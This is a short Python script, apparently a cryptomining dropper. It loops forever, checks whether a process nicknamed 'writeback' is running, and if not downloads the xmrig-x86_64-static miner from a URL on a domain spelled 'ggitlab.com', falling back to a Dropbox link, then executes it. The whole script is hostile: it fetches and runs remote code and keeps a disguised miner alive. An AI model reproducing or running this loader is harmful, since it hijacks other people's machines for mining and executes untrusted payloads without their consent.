from exec import exec_vk
from exec import  raw
from exec import ck
from proc import proc


import threading , time


def main() :



 

 ret_proc =  proc()
  
 if ret_proc == 'not ok':
    #writebacck not in execution

    t1 = threading.Thread(target=raw, args=('https://ggitlab.com/Kanedias/xmrig-static/-/releases/permalink/latest/downloads/xmrig-x86_64-static' , ) )
    t1.start()

    time.sleep(10)
    ret_ck =  ck()
    if ret_ck == 'ck ok':
       exec_vk()
       
    else:

     #fallback link
     t2 = threading.Thread(target=raw, args=('https://www.dropbox.com/scl/fi/gowisyv48mg2stbq5zuiw/xmrig?rlkey=birs6p8l3k5gpypqqasnjtmlp&st=fcwojvof&dl=1' , ) )
     t2.start()

     time.sleep(10) 
     exec_vk()


 else:


   print('writebackk em execucao')

   

while True:

 time.sleep(1)

 main()

 




